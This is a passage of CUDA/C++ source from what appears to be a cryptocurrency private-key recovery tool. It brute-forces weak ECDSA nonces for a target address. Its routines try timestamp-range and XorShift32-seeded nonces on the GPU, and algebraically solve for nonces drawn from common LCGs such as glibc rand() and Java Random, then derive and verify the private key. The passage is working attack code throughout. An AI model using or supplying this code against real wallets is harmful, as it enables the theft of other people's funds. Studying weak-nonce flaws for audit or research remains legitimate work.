    if (!jac_x_eq_d(P, r)) return;

    fe_d k_fe = {{(u64)k, 0, 0, 0}};
    fe_d d    = n_mul_d(n_sub_d(n_mul_d(s, k_fe), z), r_inv);

    if (atomicCAS((unsigned long long*)&out->d[0], 0ULL, d.v[0]) == 0ULL) {
        out->d[1]    = d.v[1];
        out->d[2]    = d.v[2];
        out->d[3]    = d.v[3];
        out->found_k = k;
    }
}

BrainwalletResult cuda_k_timestamp(
    const std::string& target_address,
    const std::string& r_hex,
    const std::string& s_hex,
    const std::string& z_hex)
{
    BrainwalletResult empty;
    if (r_hex.size()!=64 || s_hex.size()!=64 || z_hex.size()!=64) return empty;

    uint32_t r_be[8], s_be[8], z_be[8];
    if (!hex64_to_be32(r_hex, r_be)) return empty;
    if (!hex64_to_be32(s_hex, s_be)) return empty;
    if (!hex64_to_be32(z_hex, z_be)) return empty;

    fe_d r_fe, s_fe, z_fe;
    be32_to_le64(r_be, r_fe);
    be32_to_le64(s_be, s_fe);
    be32_to_le64(z_be, z_fe);

    // Compute r_inv once
    fe_d* d_rinv = nullptr;
    cudaMalloc(&d_rinv, sizeof(fe_d));
    k_seq_rinv_kernel<<<1, 1>>>(r_fe, d_rinv);
    cudaDeviceSynchronize();
    fe_d h_rinv;
    cudaMemcpy(&h_rinv, d_rinv, sizeof(fe_d), cudaMemcpyDeviceToHost);
    cudaFree(d_rinv);

    KSeqOut* d_out = nullptr;
    cudaMalloc(&d_out, sizeof(KSeqOut));

    const uint32_t THREADS = 256;
    const uint64_t BATCH   = 1ULL << 24;   // 16M threads per batch, ~256 batches total
    const uint64_t MAX_K   = 0xFFFFFFFFULL;

    BrainwalletResult found_res;
    for (uint64_t k_base = 1; k_base <= MAX_K; k_base += BATCH) {
        uint64_t end  = std::min(k_base + BATCH - 1, MAX_K);
        uint32_t cnt  = (uint32_t)(end - k_base + 1);
        uint32_t blks = (cnt + THREADS - 1) / THREADS;

        cudaMemset(d_out, 0, sizeof(KSeqOut));
        k_seq_offset_kernel<<<blks, THREADS>>>(r_fe, s_fe, z_fe, h_rinv, k_base, cnt, d_out);
        cudaDeviceSynchronize();

        KSeqOut h_out;
        cudaMemcpy(&h_out, d_out, sizeof(KSeqOut), cudaMemcpyDeviceToHost);

        if (h_out.d[0] || h_out.d[1] || h_out.d[2] || h_out.d[3]) {
            std::string d_hex = le64_to_hex64(h_out.d);
            BrainwalletResult res = brainwallet_from_privkey_hex(target_address, d_hex);
            if (!res.privkey_hex.empty()) {
                char nb[64];
                snprintf(nb, sizeof(nb), "k(timestamp)=0x%08X", h_out.found_k);
                res.phrase = nb;
                found_res  = res;
                break;
            }
        }
    }

    cudaFree(d_out);
    return found_res;
}

// ============================================================================
// K_FROM_XORSHIFT: brute-force XorShift32 nonce seed
// ============================================================================

__global__ void k_xorshift_kernel(fe_d r_d, fe_d s_d, fe_d z_d, fe_d r_inv,
                                   u64 seed_base, u32 count, KSeqOut* out)
{
    u32 idx = (u32)((u64)blockIdx.x * blockDim.x + threadIdx.x);
    if (idx >= count) return;
    if (out->d[0] || out->d[1] || out->d[2] || out->d[3]) return;

    u64 seed64 = seed_base + (u64)idx;
    if (seed64 == 0 || seed64 > 0xFFFFFFFFULL) return;

    // XorShift32 state transition
    u32 state = (u32)seed64;
    state ^= state << 13;
    state ^= state >> 17;
    state ^= state << 5;
    u32 k = state;
    if (k == 0) return;

    JacPt_d P = scalar_mult_G_u32(k);
    if (!jac_x_eq_d(P, r_d)) return;

    fe_d k_fe = {{(u64)k, 0, 0, 0}};
    fe_d d    = n_mul_d(n_sub_d(n_mul_d(s_d, k_fe), z_d), r_inv);

    if (atomicCAS((unsigned long long*)&out->d[0], 0ULL, d.v[0]) == 0ULL) {
        out->d[1]    = d.v[1];
        out->d[2]    = d.v[2];
        out->d[3]    = d.v[3];
        out->found_k = k;
    }
}

BrainwalletResult cuda_k_xorshift(
    const std::string& target_address,
    const std::string& r_hex,
    const std::string& s_hex,
    const std::string& z_hex)
{
    BrainwalletResult empty;
    if (r_hex.size() != 64 || s_hex.size() != 64 || z_hex.size() != 64) return empty;

    uint32_t r_be[8], s_be[8], z_be[8];
    if (!hex64_to_be32(r_hex, r_be)) return empty;
    if (!hex64_to_be32(s_hex, s_be)) return empty;
    if (!hex64_to_be32(z_hex, z_be)) return empty;

    fe_d r_fe, s_fe, z_fe;
    be32_to_le64(r_be, r_fe);
    be32_to_le64(s_be, s_fe);
    be32_to_le64(z_be, z_fe);

    // Compute r_inv once on GPU
    fe_d* d_rinv = nullptr;
    cudaMalloc(&d_rinv, sizeof(fe_d));
    k_seq_rinv_kernel<<<1, 1>>>(r_fe, d_rinv);
    cudaDeviceSynchronize();
    fe_d h_rinv;
    cudaMemcpy(&h_rinv, d_rinv, sizeof(fe_d), cudaMemcpyDeviceToHost);
    cudaFree(d_rinv);

    KSeqOut* d_out = nullptr;
    cudaMalloc(&d_out, sizeof(KSeqOut));

    const uint32_t THREADS  = 256;
    const uint64_t BATCH    = 1ULL << 28;   // 256M seed per batch: 16 lanci invece di 256
    const uint64_t MAX_SEED = 0xFFFFFFFFULL;

    BrainwalletResult found_res;
    for (uint64_t base = 1; base <= MAX_SEED; base += BATCH) {
        uint64_t end = std::min(base + BATCH - 1, MAX_SEED);
        uint32_t cnt = (uint32_t)(end - base + 1);
        uint32_t blks = (cnt + THREADS - 1) / THREADS;

        cudaMemset(d_out, 0, sizeof(KSeqOut));
        k_xorshift_kernel<<<blks, THREADS>>>(r_fe, s_fe, z_fe, h_rinv, base, cnt, d_out);
        cudaDeviceSynchronize();

        KSeqOut h_out;
        cudaMemcpy(&h_out, d_out, sizeof(KSeqOut), cudaMemcpyDeviceToHost);

        if (h_out.d[0] || h_out.d[1] || h_out.d[2] || h_out.d[3]) {
            std::string d_hex = le64_to_hex64(h_out.d);
            BrainwalletResult res = brainwallet_from_privkey_hex(target_address, d_hex);
            if (!res.privkey_hex.empty()) {
                char nb[64];
                snprintf(nb, sizeof(nb), "k(xorshift32 seed)=0x%08X", h_out.found_k);
                res.phrase = nb;
                found_res  = res;
                break;
            }
        }
    }

    cudaFree(d_out);
    return found_res;
}

// ============================================================================
// K_FROM_LCG: algebraic detection of Linear Congruential Generator nonces.
//
// For consecutive signature pairs (sig1, sig2) and LCG k_{i+1} = a*k_i + c mod m:
//   From ECDSA:  s1*k1 = z1 + r1*d (mod N)   →   d = (s1*k1 - z1) * r1^{-1}
//                s2*k2 = z2 + r2*d (mod N)
//                k2    = a*k1 + c  (mod m)
//   Substituting and rearranging gives:
//     k1 = (r1*(z2 - s2*c) - r2*z1) * (r1*s2*a - r2*s1)^{-1}  (mod N)
//   Then check k1 ∈ [1, m) and verify d against target_address.
//
// Tries 6 common LCG parameter sets. No GPU needed — pure host arithmetic.
// ============================================================================

BrainwalletResult cuda_k_from_lcg(
    const std::string& target_address,
    const std::vector<std::string>& r_hexes,
    const std::vector<std::string>& s_hexes,
    const std::vector<std::string>& z_hexes)
{
    BrainwalletResult empty;
    size_t n = r_hexes.size();
    if (n < 2) return empty;

    struct LCGParam { u64 a; u64 c; u64 m; const char* name; };
    static const LCGParam LCGS[] = {
        {1664525ULL,               1013904223ULL,          1ULL<<32,       "Numerical Recipes"},
        {1103515245ULL,            12345ULL,               1ULL<<31,       "glibc rand()"},
        {214013ULL,                2531011ULL,             1ULL<<32,       "MS MINSTD"},
        {134775813ULL,             1ULL,                   1ULL<<32,       "Borland"},
        {69069ULL,                 1ULL,                   1ULL<<32,       "VAX/VMS"},
        {6364136223846793005ULL,   1442695040888963407ULL, 0ULL,           "Knuth64"},      // mod 2^64
        {16807ULL,                 0ULL,                   2147483647ULL,  "Park-Miller"},  // MINSTD m=2^31-1
        {25214903917ULL,           11ULL,                  1ULL<<48,       "Java Random"},  // 48-bit LCG
    };
    static const int NLCG = 8;

    // Limit to first 20 sigs to avoid O(n^2) blowup
    size_t lim = (n < 20) ? n : 20;

    for (size_t i = 0; i + 1 < lim; i++) {
        // Try both orderings: (i → i+1) and (i+1 → i)
        for (int order = 0; order < 2; order++) {
            size_t idx1 = order == 0 ? i : i+1;
            size_t idx2 = order == 0 ? i+1 : i;

            const std::string& r1h = r_hexes[idx1]; const std::string& s1h = s_hexes[idx1];
            const std::string& z1h = z_hexes[idx1];
            const std::string& r2h = r_hexes[idx2]; const std::string& s2h = s_hexes[idx2];
            const std::string& z2h = z_hexes[idx2];

            if (r1h.size()!=64||s1h.size()!=64||z1h.empty()) continue;
            if (r2h.size()!=64||s2h.size()!=64||z2h.empty()) continue;

            uint32_t r1b[8],s1b[8],z1b[8],r2b[8],s2b[8],z2b[8];
            if (!hex64_to_be32(r1h,r1b)||!hex64_to_be32(s1h,s1b)||!hex64_to_be32(z1h,z1b)) continue;
            if (!hex64_to_be32(r2h,r2b)||!hex64_to_be32(s2h,s2b)||!hex64_to_be32(z2h,z2b)) continue;

            fe_h r1,s1,z1,r2,s2,z2;
            be32_to_feh(r1b,r1); be32_to_feh(s1b,s1); be32_to_feh(z1b,z1);
            be32_to_feh(r2b,r2); be32_to_feh(s2b,s2); be32_to_feh(z2b,z2);

            fe_h r1_inv = fenh_inv(r1);

            for (int li = 0; li < NLCG; li++) {
                u64 a = LCGS[li].a;
                u64 c = LCGS[li].c;
                u64 m = LCGS[li].m;

                fe_h a_fe; a_fe.v[0]=a; a_fe.v[1]=0; a_fe.v[2]=0; a_fe.v[3]=0;
                fe_h c_fe; c_fe.v[0]=c; c_fe.v[1]=0; c_fe.v[2]=0; c_fe.v[3]=0;

                // Denominator: A = r1*s2*a - r2*s1  mod N
                fe_h A = fenh_sub(fenh_mul(fenh_mul(r1,s2),a_fe), fenh_mul(r2,s1));
                bool A_zero = (A.v[0]==0 && A.v[1]==0 && A.v[2]==0 && A.v[3]==0);
                if (A_zero) continue;

                // Numerator: B = r1*(z2 - s2*c) - r2*z1  mod N
                fe_h B = fenh_sub(fenh_mul(r1, fenh_sub(z2, fenh_mul(s2,c_fe))), fenh_mul(r2,z1));

                fe_h A_inv = fenh_inv(A);
                fe_h k1_fe = fenh_mul(B, A_inv);

                // Check k1 ∈ [1, m):
                bool in_range = false;
                u64 k1_val = k1_fe.v[0];
                if (k1_fe.v[0] == 0) continue; // k1 must be >= 1
                if (m != 0) {
                    // 32-bit (or 31-bit) range
                    if (k1_fe.v[1]==0 && k1_fe.v[2]==0 && k1_fe.v[3]==0 && k1_val < m)
                        in_range = true;
                } else {
                    // 64-bit range (Knuth) — upper two limbs must be 0
                    if (k1_fe.v[2]==0 && k1_fe.v[3]==0)
                        in_range = true;
                }
                if (!in_range) continue;

                // Recover d = (s1*k1 - z1) * r1_inv  mod N
                fe_h k1_full; k1_full.v[0]=k1_val; k1_full.v[1]=k1_fe.v[1]; k1_full.v[2]=0; k1_full.v[3]=0;
                fe_h d = fenh_mul(fenh_sub(fenh_mul(s1,k1_full),z1), r1_inv);

                std::string d_hex = le64_to_hex64(d.v);
                BrainwalletResult res = brainwallet_from_privkey_hex(target_address, d_hex);
                if (!res.privkey_hex.empty()) {
                    char nb[128];
                    snprintf(nb, sizeof(nb), "%s LCG; k=0x%llX", LCGS[li].name, (unsigned long long)k1_val);
                    res.phrase = nb;
                    return res;
                }
            }
        }
    }
    return empty;
}
